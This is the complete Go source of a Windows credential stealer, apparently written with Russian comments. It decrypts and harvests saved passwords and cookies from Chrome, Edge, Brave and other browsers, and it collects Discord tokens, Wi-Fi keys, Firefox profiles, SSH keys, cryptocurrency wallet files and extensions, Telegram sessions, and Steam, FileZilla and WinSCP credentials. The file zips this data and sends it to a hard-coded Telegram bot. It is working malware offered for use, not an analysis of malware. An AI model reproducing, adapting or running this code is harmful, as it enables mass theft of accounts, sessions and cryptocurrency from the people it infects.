//go:build windows

package main

import (
 "archive/zip"
 "bytes"
 "crypto/aes"
 "crypto/cipher"
 "crypto/hmac"
 "crypto/sha1"
 "database/sql"
 "encoding/base64"
 "encoding/json"
 "fmt"
 "io"
 "mime/multipart"
 "net/http"
 "os"
 "os/exec"
 "path/filepath"
 "regexp"
 "strings"
 "syscall"
 "time"
 "unsafe"

 _ "modernc.org/sqlite"
)

// ---------- DPAPI ----------

var (
 crypt32  = syscall.NewLazyDLL("crypt32.dll")
 kernel32 = syscall.NewLazyDLL("kernel32.dll")
)

type dataBlob struct {
 cbData uint32
 pbData *byte
}

func dpapi(data []byte) []byte {
 if len(data) == 0 {
  return nil
 }
 in := dataBlob{uint32(len(data)), &data[0]}
 var out dataBlob
 r, _, _ := crypt32.NewProc("CryptUnprotectData").Call(
  uintptr(unsafe.Pointer(&in)), 0, 0, 0, 0, 0, uintptr(unsafe.Pointer(&out)))
 if r == 0 || out.cbData == 0 {
  return nil
 }
 defer kernel32.NewProc("LocalFree").Call(uintptr(unsafe.Pointer(out.pbData)))
 res := make([]byte, out.cbData)
 copy(res, unsafe.Slice(out.pbData, out.cbData))
 return res
}

// ---------- PBKDF2 (SHA1) ----------

func pbkdf2(pass, salt []byte, iter, keyLen int) []byte {
 h := hmac.New(sha1.New, pass)
 hashLen := h.Size()
 numBlocks := (keyLen + hashLen - 1) / hashLen
 var out []byte
 for block := 1; block <= numBlocks; block++ {
  h.Reset()
  h.Write(salt)
  h.Write([]byte{byte(block >> 24), byte(block >> 16), byte(block >> 8), byte(block)})
  u := h.Sum(nil)
  t := make([]byte, len(u))
  copy(t, u)
  for i := 1; i < iter; i++ {
   h.Reset()
   h.Write(u)
   u = h.Sum(nil)
   for j := range t {
    t[j] ^= u[j]
   }
  }
  out = append(out, t...)
 }
 return out[:keyLen]
}

// ---------- AES-GCM ----------

func gcmDecrypt(key, nonce, ct, tag []byte) []byte {
 block, err := aes.NewCipher(key)
 if err != nil {
  return nil
 }
 aead, err := cipher.NewGCM(block)
 if err != nil {
  return nil
 }
 data := append(append([]byte{}, ct...), tag...)
 plain, err := aead.Open(nil, nonce, data, nil)
 if err != nil {
  return nil
 }
 return plain
}

// ---------- Collector ----------

type Collector struct {
 files map[string][]byte
 rep   *strings.Builder
}

func newCollector() *Collector {
 return &Collector{files: map[string][]byte{}, rep: &strings.Builder{}}
}

func (c *Collector) logf(f string, a ...any) { fmt.Fprintf(c.rep, f+"\n", a...) }

func (c *Collector) addFile(name, path string) {
 data, err := os.ReadFile(path)
 if err != nil {
  return
 }
 c.files[name] = data
}

func (c *Collector) addBytes(name string, data []byte) { c.files[name] = data }

func (c *Collector) zip() []byte {
 var buf bytes.Buffer
 zw := zip.NewWriter(&buf)
 c.addBytes("report.txt", []byte(c.rep.String()))
 for n, d := range c.files {
  w, err := zw.Create(n)
  if err != nil {
   continue
  }
  w.Write(d)
 }
 zw.Close()
 return buf.Bytes()
}

// ---------- Token scan ----------

var tokenRe = regexp.MustCompile(`(mfa\.[\w-]{80,90})|([\w-]{23,28}\.[\w-]{6}\.[\w-]{27,40})`)

func (c *Collector) scanLevelDB(dir string) {
 seen := map[string]bool{}
 filepath.Walk(dir, func(p string, info os.FileInfo, err error) error {
  if err != nil || info == nil || info.IsDir() {
   return nil
  }
  if !strings.HasSuffix(p, ".ldb") && !strings.HasSuffix(p, ".log") {
   return nil
  }
  data, err := os.ReadFile(p)
  if err != nil {
   return nil
  }
  for _, m := range tokenRe.FindAllString(string(data), -1) {
   if !seen[m] {
    seen[m] = true
    c.logf("TOKEN: %s", m)
   }
  }
  return nil
 })
}

// ---------- System ----------
func (c *Collector) collectSystem() {
 host, _ := os.Hostname()
 user := os.Getenv("USERNAME")
 c.logf("HOST: %s\nUSER: %s\nOS: %s\nARCH: %s", host, user, "Windows", "amd64")
 c.logf("TIME: %s", time.Now().Format(time.RFC3339))
 for _, k := range []string{"USERPROFILE", "APPDATA", "LOCALAPPDATA", "USERNAME", "COMPUTERNAME"} {
  c.logf("ENV %s=%s", k, os.Getenv(k))
 }
}

func (c *Collector) collectProcesses() {
 out, _ := exec.Command("cmd", "/c", "tasklist").Output()
 c.logf("--- PROCESSES ---\n%s", string(out))
}

func (c *Collector) collectWifi() {
 out, _ := exec.Command("cmd", "/c", "netsh wlan show profiles").Output()
 re := regexp.MustCompile(`All User Profile\s*:\s*(.+)`)
 c.logf("--- WIFI ---")
 for _, m := range re.FindAllStringSubmatch(string(out), -1) {
  name := strings.TrimSpace(m[1])
  o2, _ := exec.Command("cmd", "/c", fmt.Sprintf(`netsh wlan show profile name="%s" key=clear`, name)).Output()
  kr := regexp.MustCompile(`Key Content\s*:\s*(.+)`)
  if km := kr.FindStringSubmatch(string(o2)); km != nil {
   c.logf("WIFI %s : %s", name, strings.TrimSpace(km[1]))
  }
 }
}

// ---------- Discord ----------

func (c *Collector) collectDiscord() {
 base := os.Getenv("APPDATA")
 appDirs := []string{
  filepath.Join(base, "discord"),
  filepath.Join(base, "discordptb"),
  filepath.Join(base, "discordcanary"),
  filepath.Join(base, "Lightcord"),
 }
 for _, d := range appDirs {
  c.scanLevelDB(filepath.Join(d, "Local Storage", "leveldb"))
 }
 // Discord токены шифруются DPAPI в уровне "leveldb" — уже сняты regex'ом
 // + копируем целиком leveldb на всякий случай
 for _, d := range appDirs {
  filepath.Walk(filepath.Join(d, "Local Storage"), func(p string, info os.FileInfo, err error) error {
   if err != nil || info == nil || info.IsDir() {
    return nil
   }
   c.addFile("discord/"+filepath.Base(d)+"/"+filepath.Base(p), p)
   return nil
  })
 }
}

// ---------- Browsers ----------

func (c *Collector) browserDirs() []string {
 a := os.Getenv("LOCALAPPDATA")
 rb := os.Getenv("APPDATA")
 return []string{
  filepath.Join(a, "Google", "Chrome", "User Data"),
  filepath.Join(a, "Microsoft", "Edge", "User Data"),
  filepath.Join(a, "BraveSoftware", "Brave-Browser", "User Data"),
  filepath.Join(a, "Vivaldi", "User Data"),
  filepath.Join(a, "Yandex", "YandexBrowser", "User Data"),
  filepath.Join(rb, "Opera Software", "Opera Stable"),
 }
}

func (c *Collector) chromeKey(userData string) []byte {
 raw, err := os.ReadFile(filepath.Join(userData, "Local State"))
 if err != nil {
  return nil
 }
 var ls struct {
  OsCrypt struct {
   EncryptedKey string `json:"encrypted_key"`
  } `json:"os_crypt"`
 }
 json.Unmarshal(raw, &ls)
 if ls.OsCrypt.EncryptedKey == "" {
  return nil
 }
 key, err := base64.StdEncoding.DecodeString(ls.OsCrypt.EncryptedKey)
 if err != nil || len(key) < 5 {
  return nil
 }
 return dpapi(key[5:])
}

func (c *Collector) decryptChromeValue(key []byte, enc []byte, old bool) string {
 if len(enc) == 0 {
  return ""
 }
 if len(enc) > 3 && (string(enc[:3]) == "v10" || string(enc[:3]) == "v20") {
  if string(enc[:3]) == "v20" {
   return "" // App-bound, не расшифровать без DPAPI-ключа
  }
  if len(enc) >= 3+12+16 {
   nonce := enc[3 : 3+12]
   ct := enc[3+12 : len(enc)-16]
   tag := enc[len(enc)-16:]
   p := gcmDecrypt(key, nonce, ct, tag)
   return string(p)
  }
  return ""
 }
 if old {
  return string(dpapi(enc))
 }
 // fallback: старый Chrome (до v80) — DPAPI
 return string(dpapi(enc))
}
func (c *Collector) collectBrowsers() {
 for _, ud := range c.browserDirs() {
  if _, err := os.Stat(ud); err != nil {
   continue
  }
  key := c.chromeKey(ud)
  c.scanLevelDB(ud) // поиск токенов Discord/кошельков по всему профилю
  // профили: Default, Profile 1, ...
  profiles := []string{"Default"}
  entries, _ := os.ReadDir(ud)
  for _, e := range entries {
   if e.IsDir() && strings.HasPrefix(e.Name(), "Profile ") {
    profiles = append(profiles, e.Name())
   }
  }
  for _, prof := range profiles {
   pdir := filepath.Join(ud, prof)
   c.dumpChromeLogins(pdir, key)
   c.dumpChromeCookies(pdir, key)
  }
 }
 c.collectFirefox()
}

func (c *Collector) copyDB(p string) (string, bool) {
 data, err := os.ReadFile(p)
 if err != nil {
  return "", false
 }
 tmp := filepath.Join(os.TempDir(), fmt.Sprintf("db_%d.db", time.Now().UnixNano()))
 os.WriteFile(tmp, data, 0600)
 return tmp, true
}

func (c *Collector) dumpChromeLogins(pdir string, key []byte) {
 src := filepath.Join(pdir, "Login Data")
 tmp, ok := c.copyDB(src)
 if !ok {
  return
 }
 defer os.Remove(tmp)
 db, err := sql.Open("sqlite", tmp)
 if err != nil {
  return
 }
 defer db.Close()
 rows, err := db.Query("SELECT origin_url, username_value, password_value FROM logins")
 if err != nil {
  return
 }
 defer rows.Close()
 for rows.Next() {
  var url, user string
  var enc []byte
  if err := rows.Scan(&url, &user, &enc); err != nil {
   continue
  }
  pass := c.decryptChromeValue(key, enc, true)
  if pass == "" {
   pass = c.decryptChromeValue(key, enc, false)
  }
  c.logf("LOGIN [%s] %s | %s | %s", filepath.Base(pdir), url, user, pass)
 }
}

func (c *Collector) dumpChromeCookies(pdir string, key []byte) {
 src := filepath.Join(pdir, "Cookies")
 if _, err := os.Stat(src); err != nil {
  src = filepath.Join(pdir, "Network", "Cookies")
 }
 tmp, ok := c.copyDB(src)
 if !ok {
  return
 }
 defer os.Remove(tmp)
 db, err := sql.Open("sqlite", tmp)
 if err != nil {
  return
 }
 defer db.Close()
 rows, err := db.Query("SELECT host_key, name, value, encrypted_value FROM cookies")
 if err != nil {
  return
 }
 defer rows.Close()
 for rows.Next() {
  var host, name, val string
  var enc []byte
  if err := rows.Scan(&host, &name, &val, &enc); err != nil {
   continue
  }
  if val == "" && len(enc) > 0 {
   val = c.decryptChromeValue(key, enc, false)
  }
  if val != "" {
   c.logf("COOKIE [%s] %s | %s = %s", filepath.Base(pdir), host, name, val)
  }
 }
}

func (c *Collector) collectFirefox() {
 base := filepath.Join(os.Getenv("APPDATA"), "Mozilla", "Firefox", "Profiles")
 entries, err := os.ReadDir(base)
 if err != nil {
  return
 }
 for _, e := range entries {
  if !e.IsDir() {
   continue
  }
  p := filepath.Join(base, e.Name())
  for _, f := range []string{"logins.json", "key4.db", "cookies.sqlite", "places.sqlite", "cert9.db"} {
   c.addFile("firefox/"+e.Name()+"/"+f, filepath.Join(p, f))
  }
  c.logf("FIREFOX profile copied: %s", e.Name())
 }
}

// ---------- SSH ----------

func (c *Collector) collectSSH() {
 home, _ := os.UserHomeDir()
 sshDir := filepath.Join(home, ".ssh")
 entries, err := os.ReadDir(sshDir)
 if err != nil {
  return
 }
 for _, e := range entries {
  if e.IsDir() {
   continue
  }
  c.addFile("ssh/"+e.Name(), filepath.Join(sshDir, e.Name()))
 }
 c.logf("SSH files collected from %s", sshDir)
}

// ---------- Wallets ----------

func (c *Collector) collectWallets() {
 rb := os.Getenv("APPDATA")
 lb := os.Getenv("LOCALAPPDATA")

 // файловые кошельки
 walletPaths := map[string]string{
  "exodus":    filepath.Join(rb, "Exodus"),
  "electrum":  filepath.Join(rb, "Electrum", "wallets"),
  "bitcoin":   filepath.Join(rb, "Bitcoin"),
  "ethereum":  filepath.Join(rb, "Ethereum", "keystore"),
  "atomic":    filepath.Join(rb, "Atomic", "Local Storage", "leveldb"),
  "monero":    filepath.Join(rb, "Monero"),
  "coinomi":   filepath.Join(rb, "Coinomi"),
  "ledger":    filepath.Join(lb, "Ledger Live"),
  "tonkeeper": filepath.Join(rb, "Tonkeeper"),
  "mytonwallet": filepath.Join(rb, "MyTonWallet"),
 }
 for name, p := range walletPaths {
  filepath.Walk(p, func(fp string, info os.FileInfo, err error) error {
   if err != nil || info == nil {
    return nil
   }
   if info.IsDir() {
    return nil
   }
   // ограничим размер одним файлом
   if info.Size() > 32*1024*1024 {
    return nil
   }
   c.addFile("wallets/"+name+"/"+filepath.Base(fp), fp)
   return nil
  })
  c.logf("WALLET path: %s", p)
 }

 // браузерные расширения-кошельки (MetaMask, Phantom, TON-кошельки, TronLink и т.д.)
 for _, ud := range c.browserDirs() {
  c.collectWalletExtensions(ud)
 }
}

func (c *Collector) collectWalletExtensions(userData string) {
 // ключевые слова в названии расширения
 keys := []string{"wallet", "ton", "metamask", "phantom", "keplr", "tron", "coinbase", "exodus", "trust", "rabby"}
 profiles := []string{"Default"}
 entries, _ := os.ReadDir(userData)
 for _, e := range entries {
  if e.IsDir() && strings.HasPrefix(e.Name(), "Profile ") {
   profiles = append(profiles, e.Name())
  }
 }
 for _, prof := range profiles {
  extDir := filepath.Join(userData, prof, "Extensions")
  es, err := os.ReadDir(extDir)
  if err != nil {
   continue
  }
  for _, ext := range es {
   // ищем manifest.json в любой версии расширения
   name := ""
   ves, _ := os.ReadDir(filepath.Join(extDir, ext.Name()))
   for _, v := range ves {
    mp := filepath.Join(extDir, ext.Name(), v.Name(), "manifest.json")
    raw, err := os.ReadFile(mp)
    if err != nil {
     continue
    }
    var mf struct{ Name string `json:"name"` }
    json.Unmarshal(raw, &mf)
    name = strings.ToLower(mf.Name)
    break
   }
   matched := false
   for _, k := range keys {
    if strings.Contains(name, k) {
     matched = true
     break
    }
   }
   if !matched {
    continue
   }
   // копируем LevelDB и IndexedDB расширения
   for _, sub := range []string{"Local Extension Settings", "IndexedDB"} {
    base := filepath.Join(userData, prof, sub, ext.Name())
    filepath.Walk(base, func(p string, info os.FileInfo, err error) error {
     if err != nil || info == nil || info.IsDir() {
      return nil
     }
     if info.Size() > 16*1024*1024 {
      return nil
     }
     c.addFile("wallets/ext/"+name+"/"+filepath.Base(p), p)
     return nil
    })
   }
   c.logf("EXT WALLET: %s (%s)", name, ext.Name())
  }
 }
}

// ---------- Telegram ----------

func (c *Collector) collectTelegram() {
 td := filepath.Join(os.Getenv("APPDATA"), "Telegram Desktop", "tdata")
 filepath.Walk(td, func(p string, info os.FileInfo, err error) error {
  if err != nil || info == nil || info.IsDir() {
   return nil
  }
  if info.Size() > 16*1024*1024 {
   return nil
  }
  c.addFile("telegram/tdata/"+filepath.Base(p), p)
  return nil
 })
 c.logf("TELEGRAM tdata collected: %s", td)
}

// ---------- Steam / FileZilla / WinSCP ----------

func (c *Collector) collectGaming() {
 rb := os.Getenv("APPDATA")
 c.addFile("steam/loginusers.vdf", filepath.Join(rb, "Steam", "config", "loginusers.vdf"))
 sf, _ := filepath.Glob(filepath.Join(os.Getenv("PROGRAMFILES(X86)"), "Steam", "config", "ssfn*"))
 for _, p := range sf {
  c.addFile("steam/"+filepath.Base(p), p)
 }
 c.addFile("filezilla/recentservers.xml", filepath.Join(rb, "FileZilla", "recentservers.xml"))
 c.addFile("filezilla/sitemanager.xml", filepath.Join(rb, "FileZilla", "sitemanager.xml"))
 c.addFile("winscp/WinSCP.ini", filepath.Join(rb, "WinSCP.ini"))
}

// ---------- Exfil ----------

func (c *Collector) sendTG(token, chatID string, data []byte) error {
 var body bytes.Buffer
 mw := multipart.NewWriter(&body)
 mw.WriteField("chat_id", chatID)
 fw, err := mw.CreateFormFile("document", "stealer.zip")
 if err != nil {
  return err
 }
 fw.Write(data)
 mw.Close()

 req, err := http.NewRequest("POST", "https://api.telegram.org/bot"+token+"/sendDocument", &body)
 if err != nil {
  return err
 }
 req.Header.Set("Content-Type", mw.FormDataContentType())
 resp, err := http.DefaultClient.Do(req)
 if err != nil {
  return err
 }
 defer resp.Body.Close()
 io.Copy(io.Discard, resp.Body)
 return nil
}

// ---------- Main ----------

func main() {
 const (
    TG_TOKEN = "9163496554:AAE4Mf190l8AV1nXr2jLldpww0BToB7TOTc"
    TG_CHAT  = "8062084595"
)
 c := newCollector()
 c.collectSystem()
 c.collectProcesses()
 c.collectWifi()
 c.collectDiscord()
 c.collectBrowsers()
 c.collectSSH()
 c.collectWallets()
 c.collectTelegram()
 c.collectGaming()

 data := c.zip()
 os.WriteFile("output.zip", data, 0644) // резервная копия
 c.sendTG(TG_TOKEN, TG_CHAT, data) // отправка в Telegram
}